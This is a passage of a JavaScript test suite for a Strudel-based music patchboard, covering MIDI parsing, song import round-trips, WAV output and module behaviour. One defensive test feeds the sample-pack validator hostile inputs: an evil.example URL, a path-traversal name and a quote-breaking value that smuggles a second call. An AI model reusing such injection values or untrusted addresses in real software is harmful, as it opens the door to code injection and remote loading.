    const { emptyGraph: eg3 } = await import('../src/graph.js'), g = eg3(), src = makeNode('melody', 0, 0), f = makeNode('fast', 0, 0), sl = makeNode('slow', 0, 0), sy = makeNode('synth', 0, 0), m = makeNode('mixer', 0, 0), o = makeNode('output', 0, 0);
    m.params.n = 3; g.nodes.push(src, f, sl, sy, m, o);
    const wr = (a, an, c, cn) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: an }, to: { node: c.id, port: cn } });
    wr(src, 'out', sy, 'in'); wr(sy, 'out', f, 'in'); wr(sy, 'out', sl, 'in'); wr(f, 'out', m, 'in1'); wr(sl, 'out', m, 'in2'); wr(m, 'out', o, 'in');
    const c = compile(g), tags = (id) => c.segments.filter((x) => x.node === id).map((x) => (x.mix || []).join('+'));
    check('Mixer: each branch of a shared source carries the tag of its own strip', tags(src.id).length >= 2 && tags(src.id).includes(m.id + ':in1') && tags(src.id).includes(m.id + ':in2') && !tags(src.id).some((t) => t.includes('in1') && t.includes('in2')), JSON.stringify(tags(src.id)));
  }
  const { guardCode } = await import('../src/guard.js');
  check('Mixer: the code with mul(postgain(..)) passes the safety guard', !guardCode(code));
  const back = importStrudel(code).graph;
  check('Mixer: master volume written as mul(postgain(..)) reads back as the same board', back.nodes.find((n) => n.type === 'output').params.mvol === 0.85 && back.nodes.find((n) => n.type === 'mixer').params.strips[0].vol === 0.3);
}

// ---------- MIDI keyboard input ----------
{
  // A fake Web MIDI port that behaves like Chrome's: messages arrive only once the port is open (addEventListener does not open it)
  const ls = []; let opened = false;
  const port = { id: 'p1', name: 'Piano', state: 'connected', open() { opened = true; return Promise.resolve(this); }, addEventListener(_t, f) { ls.push(f); }, removeEventListener(_t, f) { ls.splice(ls.indexOf(f), 1); } };
  const prev = Object.getOwnPropertyDescriptor(globalThis, 'navigator');
  Object.defineProperty(globalThis, 'navigator', { configurable: true, value: { requestMIDIAccess: async () => ({ inputs: new Map([['p1', port]]) }) } });
  const { openMidi } = await import('../src/midiin.js');
  const m = await openMidi(), got = [];
  const stop = m.listen('p1', (k, n, v) => got.push([k, n, Math.round(v * 100)]));
  for (const f of ls) if (opened) { f({ data: [0x90, 60, 127], timeStamp: 5 }); f({ data: [0x90, 60, 0], timeStamp: 9 }); }
  stop();
  check('MIDI keyboard: the port is opened (Chrome sends nothing otherwise) and note-on and note-off arrive', opened && got.length === 2 && got[0].join() === 'on,60,100' && got[1].join() === 'off,60,0' && ls.length === 0);
  if (prev) Object.defineProperty(globalThis, 'navigator', prev); else delete globalThis.navigator;
}

// ---------- MIDI file import ----------
{
  const { parseMidi, pickGrid, isMidiFile } = await import('../src/midifile.js');
  const { cleanParams } = await import('../src/validate.js');
  const { takeToPattern } = await import('../src/takecode.js');
  const vl = (v) => { const b = [v & 0x7f]; while ((v >>= 7)) b.unshift((v & 0x7f) | 0x80); return b; };
  const trk = (...evs) => { const d = evs.flat(); return [0x4d, 0x54, 0x72, 0x6b, (d.length >>> 24) & 255, (d.length >>> 16) & 255, (d.length >>> 8) & 255, d.length & 255, ...d]; };
  const hdr = (fmt, n, ppq) => [0x4d, 0x54, 0x68, 0x64, 0, 0, 0, 6, 0, fmt, 0, n, ppq >> 8, ppq & 255];
  const meta = (dt, type, ...body) => [...vl(dt), 0xff, type, body.length, ...body];
  const name = (t) => [...t].map((c) => c.charCodeAt(0));
  // format 1, 96 ticks a beat: a tempo track (90 bpm, 3/4) and a piano track using running status: c4 for a beat, then e4 and g4 together for two beats, and a drum hit on channel 10
  const tempo = trk(meta(0, 0x51, 0x0a, 0x2c, 0x2a), meta(0, 0x58, 3, 2, 24, 8), meta(0, 0x2f));
  const piano = trk(meta(0, 0x03, ...name('Piano')), [0, 0x90, 60, 100], [96, 60, 0], [0, 64, 80], [0, 67, 80], [...vl(192), 0x80, 64, 0], [0, 67, 0], meta(0, 0x2f));
  const drum = trk([0, 0x99, 36, 127], [48, 0x89, 36, 0], meta(0, 0x2f));
  const file = new Uint8Array([...hdr(1, 3, 96), ...tempo, ...piano, ...drum]);
  const r = parseMidi(file);
  check('MIDI: a file is read into a tempo, a time signature and one take for each track that has notes', !r.error && r.bpm === 90 && r.beatsPerBar === 3 && r.tracks.length === 2 && r.tracks[0].name === 'Piano' && r.tracks[1].drums && r.tracks[1].name === 'Drums');
  const ev = r.tracks[0].events;
  check('MIDI: notes come out in beats with their length and loudness (running status and a note-on of velocity 0 as the note-off are understood)', ev.length === 3 && ev[0].n === 60 && ev[0].t === 0 && ev[0].d === 1 && Math.abs(ev[0].v - 0.79) < 0.01 && ev[1].t === 1 && ev[1].d === 2 && ev[2].n === 67 && ev[2].d === 2);
  check('MIDI: the drum channel is marked as drums, and its half-beat hit is half a beat long', r.tracks[1].events[0].d === 0.5 && r.tracks[1].channel === 10);
  const tk = cleanParams('take', { name: 'x', grid: pickGrid(ev), bpm: r.bpm, beats: r.beatsPerBar, events: ev });
  check('MIDI: an imported track passes the Take module\'s checks unchanged and becomes a pattern', tk.events.length === 3 && takeToPattern({ bpm: r.bpm, beatsPerBar: r.beatsPerBar, events: tk.events }, { grid: tk.grid }).notes === 3 && pickGrid(ev) === 4);
  check('MIDI: notes off the 16th grid choose the triplet grid', pickGrid([{ t: 0.33, d: 1, n: 60, v: 1 }]) === 12);
  check('MIDI: a file that is not MIDI, a frames-based file and a file with no notes are refused with a reason', !!parseMidi(new Uint8Array([1, 2, 3])).error && /frames/.test(parseMidi(new Uint8Array([...hdr(1, 1, 96).slice(0, 12), 0xe7, 0x28, ...trk(meta(0, 0x2f))])).error) && /no notes/.test(parseMidi(new Uint8Array([...hdr(0, 1, 96), ...trk(meta(0, 0x2f))])).error));
  const held = parseMidi(new Uint8Array([...hdr(0, 1, 96), ...trk([0, 0x90, 60, 90], [96, 0x90, 62, 90], meta(192, 0x2f))]));
  check('MIDI: a note never released ends with the track, and a cut-off file still gives the notes before the cut', held.tracks[0].events[0].d === 3 && held.tracks[0].events[1].d === 2 && parseMidi(file.slice(0, 66)).tracks?.[0]?.events.length >= 1);
  check('MIDI: file names and the MThd marker are both recognised', isMidiFile('a.MID') && isMidiFile('noname', file) && !isMidiFile('a.txt', new Uint8Array([1, 2, 3, 4, 5])));
}


// ---------- many lines that play one sound are folded ----------
{
  const { readFileSync } = await import('node:fs');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const src = readFileSync(new URL('../tools/made-to-stray.strudel', import.meta.url), 'utf8');
  const r = imp(src);
  const sig = async (code) => {   // what plays: when, which note, how loud (gain times velocity), over four cycles
    const ev = (await evaluate(code, false)).queryArc(0, 4).filter((h) => h.hasOnset());
    return ev.map((h) => `${h.whole.begin.valueOf().toFixed(4)} ${h.value.note} ${((h.value.gain ?? 1) * (h.value.velocity ?? 1)).toFixed(3)}`).sort();
  };
  const code = compile(r.graph).code, a = await sig(src), b = await sig(code);
  check('Fold: the 17 near-identical lines of a rhythm come in as 24 modules instead of 49 (one Instrument, ten Note Patterns, nine Lates, three Stacks)', r.graph.nodes.length === 24 && r.graph.nodes.filter((n) => n.type === 'synth').length === 1);
  check('Fold: it still plays the same notes at the same moments and loudness, and passes the guard', a.length === b.length && a.length > 20 && a.every((x, i) => x === b[i]) && !gc(code));
  const gainOnly = imp('$: cat(note("c4 ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~"), note("~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~")).s("triangle").gain(0.5)\n$: cat(note("~ ~ e4 ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~"), note("~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ g4")).s("triangle").gain(0.25)\n');
  check('Fold: two lines that differ only in notes and gain become one Note Pattern with velocities and one Instrument', gainOnly.graph.nodes.length === 3 && gainOnly.graph.nodes.some((n) => n.type === 'notetext' && /0\.5/.test(n.params.vel) && /e4/.test(n.params.text) && /g4/.test(n.params.text) && /c4/.test(n.params.text)));
  const clash = imp('$: cat(note("c4 ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~"), note("~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~")).s("triangle").gain(0.5)\n$: cat(note("e4 e4 ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~"), note("~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~")).s("triangle").gain(0.25)\n');
  check('Fold: lines that play on the same step are not mixed into one pattern', clash.graph.nodes.filter((n) => n.type === 'notetext').length === 2);
  const other = imp('$: cat(note("c4 ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~"), note("~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~")).s("triangle")\n$: cat(note("~ ~ e4 ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~"), note("~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~ ~")).s("sawtooth")\n');
  check('Fold: lines with different instruments are left alone', other.graph.nodes.filter((n) => n.type === 'synth').length === 2);
}


// ---------- a whole song from strudel.cc keeps all its parts ----------
{
  const { readFileSync } = await import('node:fs');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const src = readFileSync(new URL('../tools/coastline.strudel', import.meta.url), 'utf8').replace(/^samples\(.*\)\n/m, '');
  const r = imp(src), code = compile(r.graph).code;
  const sig = async (c) => (await evaluate(c, false)).queryArc(0, 16).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.valueOf().toFixed(4)} ${JSON.stringify(Object.fromEntries(Object.entries(h.value).sort()))}`).sort();
  const a = await sig(src), b = await sig(code);
  check('Coastline: a song with chords, a bass line, kept-as-written lines and a stack-wide bank imports with nothing skipped', !r.report.skipped.length && r.graph.nodes.some((n) => n.type === 'codesource') && !gc(code));
  check('Coastline: the imported board plays what the original plays over 16 cycles (drums, chords and bass; each hit with its sound, bank and effects)', a.length > 100 && a.length === b.length && a.every((x, i) => x === b[i]));
}


// ---------- sample packs and the audio recording file ----------
{
  const { validPack } = await import('../src/packs.js');
  const { wavBytes, recordingSeconds, recordingName } = await import('../src/wav.js');
  const { importStrudel: imp } = await import('../src/importer.js');
  check('Packs: github:user/repo (and a branch) are accepted; anything else (other hosts, paths, scripts) is refused', validPack('github:eddyflux/crate') && validPack('github:a-b/c.d/main') && !validPack('https://evil.example/x.json') && !validPack('github:../x') && !validPack('github:a/b/c/d') && !validPack('github:a/b c') && !validPack("github:a/b'); x('") && !validPack(5));
  const r = imp("samples('github:eddyflux/crate')\nsamples('https://evil.example/s.json')\n$: s(\"bd\").bank('crate')\n");
  check('Packs: the importer reports the GitHub pack it was asked for and ignores any other address', r.report.packs.length === 1 && r.report.packs[0] === 'github:eddyflux/crate' && r.report.notes.some((n) => /evil/.test(n) && /ignored/.test(n)));
  const w = wavBytes([Int16Array.from([0, 0, 32767, -32768]), Int16Array.from([1, -1])], 48000, 2), dv = new DataView(w.buffer);
  check('WAV: a recording becomes a 16-bit stereo file with the right header, length and samples', String.fromCharCode(...w.slice(0, 4)) === 'RIFF' && String.fromCharCode(...w.slice(8, 12)) === 'WAVE' && dv.getUint16(22, true) === 2 && dv.getUint32(24, true) === 48000 && dv.getUint32(40, true) === 12 && w.length === 56 && dv.getInt16(48, true) === 32767 && dv.getInt16(50, true) === -32768 && dv.getInt16(52, true) === 1);
  check('WAV: length in seconds and the file name', recordingSeconds([new Int16Array(96000)], 48000) === 1 && /^patchboard-\d{8}-\d{6}\.wav$/.test(recordingName(new Date(2026, 10, 21, 9, 5, 7))) && recordingName(new Date(2026, 10, 21, 9, 5, 7)) === 'patchboard-20261121-090507.wav');
}


// ---------- flat chords, piano-roll calls and double .s() in a song from strudel.cc ----------
{
  const { readFileSync } = await import('node:fs');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const { noteToMidi } = await import('@strudel/core');
  const text = readFileSync(new URL('../tools/feel-good.strudel', import.meta.url), 'utf8');
  const r = imp(text), code = compile(r.graph).code;
  const norm = (v) => { const o = { ...v }; delete o.color; if (typeof o.note === 'string') o.note = noteToMidi(o.note); if (o.gain === 1) delete o.gain; return JSON.stringify(Object.fromEntries(Object.entries(o).sort())); };
  const sig = async (c) => (await evaluate(c.replace(/\._pianoroll\(\)/g, ''), false)).queryArc(0, 16).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.valueOf().toFixed(4)} ${norm(h.value)}`).sort();
  const a = await sig(text), b = await sig(code);
  check('Feel Good: flat chords (Ebm, Db, Abm7, Bb7) become Chords modules, and nothing is skipped', !r.report.skipped.length && r.graph.nodes.some((n) => n.type === 'chords' && n.params.cells.some((c) => c.sym === 'D#m')));
  check('Feel Good: piano-roll calls become view modules and are not left in the code (the browser player has no _pianoroll), and the code passes the guard', !/_pianoroll/.test(code) && r.graph.nodes.filter((n) => n.type === 'pianoroll').length >= 3 && !gc(code));
  check('Feel Good: the imported board plays what the original plays over 16 cycles (chords with voicing, melody, bass and drums)', a.length > 300 && a.length === b.length && a.every((x, i) => x === b[i]));
}


// ---------- a patch with random and sweeping effect values ----------
{
  const { readFileSync } = await import('node:fs');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const text = readFileSync(new URL('../tools/bell.strudel', import.meta.url), 'utf8');
  const r = imp(text, { sounds: () => true }), code = compile(r.graph).code;
  const sig = async (c) => (await evaluate(c, false)).queryArc(0, 12).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.valueOf().toFixed(4)} ${JSON.stringify(Object.fromEntries(Object.entries(h.value).sort().map(([k, v]) => [k, typeof v === 'number' ? Math.round(v * 1e4) / 1e4 : v])))}`).sort();
  const a = await sig(text), b = await sig(code);
  check('Bell: euclid patterns in sound names are not reported as missing sounds, and nothing is skipped', !r.report.skipped.length && !r.report.notes.some((n) => /silent/.test(n)));
  check('Bell: a call whose value is a random or sweeping signal Patchboard cannot show is kept as written (no stray default effect, no repeated calls), and passes the guard', !/distort/.test(code) && (code.match(/\.dt\(/g) || []).length === 1 && (code.match(/\.dfb\(/g) || []).length === 1 && !gc(code));
  check('Bell: the imported board plays what the original plays over 12 cycles, random values included', a.length > 100 && a.length === b.length && a.every((x, i) => x === b[i]));
}


// ---------- a long song: long notes in brackets, when() with nested functions, a tempo on the whole stack ----------
{
  const { readFileSync } = await import('node:fs');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const text = readFileSync(new URL('../tools/riding-46.strudel', import.meta.url), 'utf8');
  const strip = (t) => t.replace(/^samples\(.*\)\n/m, '').replace(/\)\.cpm\(cpm\)/, ')');
  const r = imp(text, { sounds: () => true }), code = compile(r.graph).code;
  const sig = async (c) => (await evaluate(strip(c), false)).queryArc(0, 48).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.valueOf().toFixed(4)} ${JSON.stringify(Object.fromEntries(Object.entries(h.value).filter(([k, v]) => !((k === 'gain' || k === 'fmh') && v === 1)).sort().map(([k, v]) => [k, typeof v === 'number' ? Math.round(v * 1e4) / 1e4 : v])))}`).sort();
  const a = await sig(text), b = await sig(code);
  check('46 Cycles: nothing is skipped, the tempo set with .cpm(cpm) is the Output tempo (30 cycles a minute is 120 BPM), and the code passes the guard (nested when() functions included)', !r.report.skipped.length && r.graph.nodes.find((n) => n.type === 'output').params.bpm === 120 && !gc(code) && /\.when\(/.test(code));
  check('46 Cycles: a crush with no distort does not bring a distort(2) with it', !/distort/.test(code));
  check('46 Cycles: a rhythm with euclid steps among others ("x(8,8)!8 x(11,16)") stays as written, and no kept call is written twice', /x\(11,16\)/.test(code) && (code.match(/\.when\(/g) || []).length === 2 && (code.match(/\.struct\(/g) || []).length === 1);
  check('46 Cycles: the imported board plays what the original plays over 48 cycles', a.length > 500 && a.length === b.length && a.every((x, i) => x === b[i]));
}


// ---------- a patch with named lines (bateria00:), - rests and an object passed to _pianoroll ----------
{
  const { readFileSync } = await import('node:fs');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const text = readFileSync(new URL('../tools/oleander.strudel', import.meta.url), 'utf8');
  const r = imp(text, { sounds: (n) => ['bd', 'sd', 'hh'].includes(n) }), code = compile(r.graph).code;
  const sig = async (c) => (await evaluate(c.replace(/\._pianoroll\([^)]*\)/g, ''), false)).queryArc(0, 16).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.valueOf().toFixed(4)} ${JSON.stringify(Object.fromEntries(Object.entries(h.value).filter(([k]) => k !== 'color').sort().map(([k, v]) => [k, typeof v === 'number' ? Math.round(v * 1e4) / 1e4 : v])))}`).sort();
  const a = await sig(text), b = await sig(code);
  check('Oleander: - is a rest, so a pattern with - rests is not reported as having a silent sound called "-"', !r.report.notes.some((n) => /silent/.test(n)) && !r.report.skipped.length && !gc(code));
  check('Oleander: the imported board plays what the original plays over 16 cycles (drums, rests, a bass with sweeping filter and random resonance)', a.length > 100 && a.length === b.length && a.every((x, i) => x === b[i]));
}


// ---------- Melody Sequencer: weights inside brackets, brackets up to 12 equal parts, a bare @ (owner decision 2026-11-29; design: docs/design-melody-brackets.md) ----------
{
  const { importStrudel: imp } = await import('../src/importer.js');
  const { queryEvents: qe } = await import('../src/snapshot.js');
  const { onsets: ons } = await import('../src/events.js');
  const { parseMini: pm } = await import('../src/mini.js');
  const sig = (rec) => ons(rec).map((e) => `${e.at[0]}/${e.at[1]}|${e.dur[0]}/${e.dur[1]}|${Object.keys(e.controls).sort().map((k) => k + '=' + JSON.stringify(e.controls[k])).join(',')}`).sort();
  const same = async (a, b, to = 4) => { const x = sig(await qe(a, { from: 0, to })), y = sig(await qe(b, { from: 0, to })); return x.length > 0 && x.length === y.length && x.every((v, i) => v === y[i]); };
  const line = (str) => `$: note("${str}").s("sawtooth")\n`;
  const viaBoard = async (str) => { const r = imp(line(str), { sounds: () => true }); return { r, code: compile(r.graph).code, kind: r.graph.nodes.some((n) => n.type === 'melody') ? 'melody' : r.graph.nodes.some((n) => n.type === 'notetext') ? 'text' : 'other' }; };
  check('bare @: note("[d3@ a1 a2]") plays exactly what [d3@2 a1 a2] plays in real Strudel, and the reader says weight 2', await same(line('[d3@ a1 a2]'), line('[d3@2 a1 a2]')) && (() => { const m = pm('d3@ a1'); return (m.items || m)[0].len === 2; })());
  const wanted = ['[d3@2 a1 a2] [a1 e1@2 d1] [- c#2 a1 d#1] [a2 c1@3]', 'c3 [e3 g3 b3 d4 f4 a4] c3 e3', '[c3 e3 g3 b3 d4 f4 a4 c5 e5 g5 b5 d6] c3', '[c3@3 e3] [g3 b3@2 ~]', '[c3 ~ e3@2 ~ g3 b3 d4 f4] ~ c3 e3'];
  for (const str of wanted) {
    const { r, code, kind } = await viaBoard(str);
    check(`Melody Sequencer: "${str}" is held by the grid (not kept as text), nothing is skipped, and the board plays the same events as the original`, kind === 'melody' && !r.report.skipped.length && await same(line(str), code), `${kind}: ${r.report.notes.slice(0, 2).join(' | ').slice(0, 160)}`);
  }
  const tooMany = await viaBoard('[c3 e3 g3 b3 d4 f4 a4 c5 e5 g5 b5 d6 f6] c3');
  check('Melody Sequencer: a bracket of 13 parts stays as text (the limit is 12) and still plays the same', tooMany.kind === 'text' && await same(line('[c3 e3 g3 b3 d4 f4 a4 c5 e5 g5 b5 d6 f6] c3'), tooMany.code));
  const weightsTooMany = await viaBoard('[c3@7 e3@6] g3');
  check('Melody Sequencer: weights that add up to 13 parts stay as text and still play the same', weightsTooMany.kind === 'text' && await same(line('[c3@7 e3@6] g3'), weightsTooMany.code));
  // the Rhythm Sequencer shares the reader and writer: weights and long brackets in a struct("...") hold there too
  for (const st of ['x [x@2 ~ x] x x', 'x [x x x x x x] ~ x', 'x@3 [x@2 x]', '[x@2 ~ x@3 x] x', 'x [~@2 x x]', 'x - [x x@ x]']) {
    const src = `$: s("bd").struct("${st}")\n`, r = imp(src, { sounds: () => true }), code = compile(r.graph).code;
    check(`Rhythm Sequencer: struct("${st}") is held by the grid and plays the same hits`, r.graph.nodes.some((n) => n.type === 'rhythm') && !r.report.skipped.length && await same(src, code, 2));
  }
  {
    const src = '$: s("bd").struct("[x x x x x x x x x x x x x] x")\n', r = imp(src, { sounds: () => true });
    check('Rhythm Sequencer: a bracket of 13 hits stays in a Hit Pattern module and plays the same', r.graph.nodes.some((n) => n.type === 'hitpattern') && await same(src, compile(r.graph).code, 2));
  }
  // a property test: generated melodies with brackets, weights and rests go text -> board -> text and must keep every event (the module chosen does not matter, the sound does)
  let seed = 20261129; const rnd = (n) => { seed = (seed * 1664525 + 1013904223) >>> 0; return seed % n; };
  const NOTES = ['c3', 'd3', 'e3', 'f3', 'g3', 'a3', 'b3', 'c4'];
  const item = () => { const r = rnd(10); return r < 6 ? NOTES[rnd(NOTES.length)] : r < 8 ? '~' : '-'; };
  let melodyN = 0, bad = '';
  for (let k = 0; k < 90 && !bad; k++) {
    const top = Array.from({ length: 2 + rnd(3) }, () => {
      if (rnd(3)) { const a = item(), w = rnd(4) === 0 ? '@' + (2 + rnd(2)) : ''; return a + w; }
      const parts = Array.from({ length: 2 + rnd(5) }, () => item() + (rnd(3) === 0 ? '@' + (2 + rnd(2)) : ''));
      return '[' + parts.join(' ') + ']' + (rnd(5) === 0 ? '@2' : '');
    });
    const str = top.join(' '), { r, code, kind } = await viaBoard(str);
    if (kind === 'melody') melodyN++;
    if (r.error || !(await same(line(str), code, 2))) bad = str + ' -> ' + code.replace(/\s+/g, ' ').slice(0, 120);
  }
  check('Melody Sequencer: 90 generated melodies with brackets, weights and rests play the same events after going through the board and back', !bad, bad);
  check('Melody Sequencer: most of the generated melodies were held by the grid, not by text (so the property test really exercised it)', melodyN >= 55, String(melodyN));
}

// ---------- a pattern kept as code that ends in a drawing call (found by importing a public example, 2026-11-29): ._pianoroll() does not exist in the browser player and stopped the piece ----------
{
  const { importStrudel: imp } = await import('../src/importer.js');
  const { queryEvents: qe } = await import('../src/snapshot.js');
  const { onsets: ons } = await import('../src/events.js');
  const src = 'setcpm(100/4)\n$arp: n("0 1 2 3 2 1").fast(2)\n  .chord("<Am7 Fmaj7 C G>").voicing()\n  .s("triangle").clip(.6).delay(.3).gain(.45)\n  ._pianoroll()\n';
  const r = imp(src, { sounds: () => true }), code = compile(r.graph).code;
  const sig = (rec) => ons(rec).map((e) => `${e.at[0]}/${e.at[1]}|${e.dur[0]}/${e.dur[1]}|${Object.keys(e.controls).sort().map((k) => k + '=' + JSON.stringify(e.controls[k])).join(',')}`).sort();
  const want = sig(await qe(src.replace('._pianoroll()', ''), { from: 0, to: 8 })), got = sig(await qe(code, { from: 0, to: 8 }));
  check('Drawing call after code kept as written: the call is gone from the code and becomes a Piano Roll module', !/_pianoroll/.test(code) && r.graph.nodes.some((n) => n.type === 'pianoroll') && r.graph.nodes.some((n) => n.type === 'codesource'));
  check('Drawing call after code kept as written: the board plays the same events as the original without the drawing call', want.length > 0 && want.length === got.length && want.every((x, i) => x === got[i]));
}

// ---------- Corporeal (Codex's recording-guided study): arrange/cat sections, .late, three $: lines ----------
{
  const { readFileSync } = await import('node:fs');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const { queryEvents: qe } = await import('../src/snapshot.js');
  const { onsets: ons } = await import('../src/events.js');
  const text = readFileSync(new URL('../tools/corporeal.strudel', import.meta.url), 'utf8');
  const r = imp(text, { sounds: () => true }), code = compile(r.graph).code;
  const sig = (rec) => ons(rec).map((e) => `${e.at[0]}/${e.at[1]}|${e.dur[0]}/${e.dur[1]}|${Object.keys(e.controls).sort().map((k) => k + '=' + JSON.stringify(e.controls[k])).join(',')}`).sort();
  const a = sig(await qe(text, { from: 0, to: 12 })), b = sig(await qe(code, { from: 0, to: 12 }));
  check('Corporeal: the study imports with nothing skipped and the code passes the guard', !r.error && r.graph.nodes.length === 23 && !r.report.skipped.length && !gc(text) && !gc(code));
  check('Corporeal: the imported board plays the same 88 attacks over 12 cycles as the original, every start, length and control equal', a.length === 88 && a.length === b.length && a.every((x, i) => x === b[i]));
}


// ---------- code kept as written must not carry // comments (they would hide the rest of the line) ----------
{
  const { readFileSync } = await import('node:fs');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const text = readFileSync(new URL('../tools/dash-train.strudel', import.meta.url), 'utf8');
  const r = imp(text), code = compile(r.graph).code;
  const sig = async (c) => (await evaluate(c, false)).queryArc(0, 8).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.valueOf().toFixed(4)} ${JSON.stringify(Object.fromEntries(Object.entries(h.value).sort().map(([k, v]) => [k, typeof v === 'number' ? Math.round(v * 1e4) / 1e4 : v])))}`).sort();
  const a = await sig('setcpm(120/4)\n' + text), b = await sig(code);   // .cpm() is relative to the tempo the player is at, so both start from the same one
  check('Dash: a pattern with // comments between its calls is kept as written without the comments, so none of it is hidden, and it passes the guard', !r.report.skipped.length && !/\/\//.test(code) && /sawtooth/.test(code) && !gc(code));
  check('Dash: the imported board plays what the original plays (a rate pattern, .cpm on one pattern, sweeping filter and pan)', a.length > 5 && a.length === b.length && a.every((x, i) => x === b[i]) && a.every((x) => /sawtooth/.test(x)));
}


// ---------- evaluations never overlap ----------
{
  const { exclusive } = await import('../src/evallock.js');
  const log = [];
  const job = (name, ms, fail = false) => exclusive(async () => { log.push('start ' + name); await new Promise((r) => setTimeout(r, ms)); log.push('end ' + name); if (fail) throw new Error('x'); });
  const rs = await Promise.allSettled([job('a', 30), job('b', 5, true), job('c', 1)]);
  check('Evaluation lock: the player and the offline evaluator take turns (one finishes before the next starts, and a failure does not block the rest)', log.join(',') === 'start a,end a,start b,end b,start c,end c' && rs[1].status === 'rejected' && rs[2].status === 'fulfilled');
}


// ---------- the DJ filter works on the whole orbit ----------
{
  const { emptyGraph: eg, makeNode: mn } = await import('../src/graph.js');
  const build = (withOrbit, withDrums) => {
    const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } });
    const mel = N('notetext', { text: 'c3 e3' }), sy = N('synth', { wave: 'sawtooth' }), dj = N('djf'), out = N('output');
    let tail = sy; W(mel, sy);
    if (withOrbit) { const ob = N('orbit', { n: 2 }); W(sy, ob); tail = ob; }
    W(tail, dj); W(dj, out);
    if (withDrums) { const dr = N('sample', { name: 'hh*8' }); W(dr, out); }
    return compile(g);
  };
  const warns = (r) => r.issues.some((i) => /DJ filter filters the whole orbit/.test(i.msg));
  check('DJ filter: it warns when other sounds share its orbit (the drums would be filtered too)', warns(build(false, true)));
  check('DJ filter: no warning with an Orbit module in front of it, or when nothing else plays', !warns(build(true, true)) && !warns(build(false, false)));
}


// ---------- Slow and Fast take several cables of one kind ----------
{
  const { emptyGraph: eg, makeNode: mn, whyNot, normalize } = await import('../src/graph.js');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { guardCode: gc } = await import('../src/guard.js');
  for (const kind of ['slow', 'fast']) {
    const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b, port = 'in') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
    const a = N('notetext', { text: 'c3 e3' }), b = N('notetext', { text: 'g3 b3' }), t = N(kind, { n: 2 }), sy = N('synth', { wave: 'sawtooth' }), out = N('output');
    W(a, t); W(b, t); W(t, sy); W(sy, out);
    const removed = normalize(g), code = compile(g).code;
    check(`${kind}: two note patterns plugged into one ${kind} both stay, and the code is stack(a, b).${kind}(2) with one instrument`, !removed.length && new RegExp(`stack\\([\\s\\S]*c3 e3[\\s\\S]*g3 b3[\\s\\S]*\\)\\s*\\.${kind}\\(2\\)`).test(code) && !gc(code));
    const back = imp(code);
    check(`${kind}: that code reads back into modules with nothing skipped`, !back.report.skipped.length && back.graph.nodes.some((n) => n.type === kind));
    const hits = N('rhythm');
    check(`${kind}: a cable of another kind (a rhythm) is refused once notes are plugged in`, /already holds notes/.test(whyNot(g, hits.id, t.id, 'in') || ''));
  }
}


// ---------- ten more transform modules: Mask, Chop, Loop at, When, Superimpose, Off, Jux, Echo, Iter, Add notes ----------
{
  const { emptyGraph: eg, makeNode: mn, normalize } = await import('../src/graph.js');
  const { importStrudel: imp } = await import('../src/importer.js');
  const { guardCode: gc } = await import('../src/guard.js');
  const { cleanParams } = await import('../src/validate.js');
  const evs = async (c) => { try { return await evs0(c); } catch (e) { return 'ERROR: ' + String((e && e.message) || e); } };   // a call Strudel cannot run is a failed check with its message, not a crash
  const evs0 = async (c) => (await evaluate(c, false)).queryArc(0, 8).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()}-${h.whole.end.toFraction()} ${JSON.stringify(Object.fromEntries(Object.entries(h.value).filter(([k]) => k !== 'color').sort().map(([k, v]) => [k, typeof v === 'number' ? Math.round(v * 1e4) / 1e4 : v])))}`).sort().join('|');
  const build = (type, params, notes = true) => {
    const g = eg(), N = (ty, p = {}) => { const n = mn(ty, 0, 0, p); g.nodes.push(n); return n; }, W = (a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } });
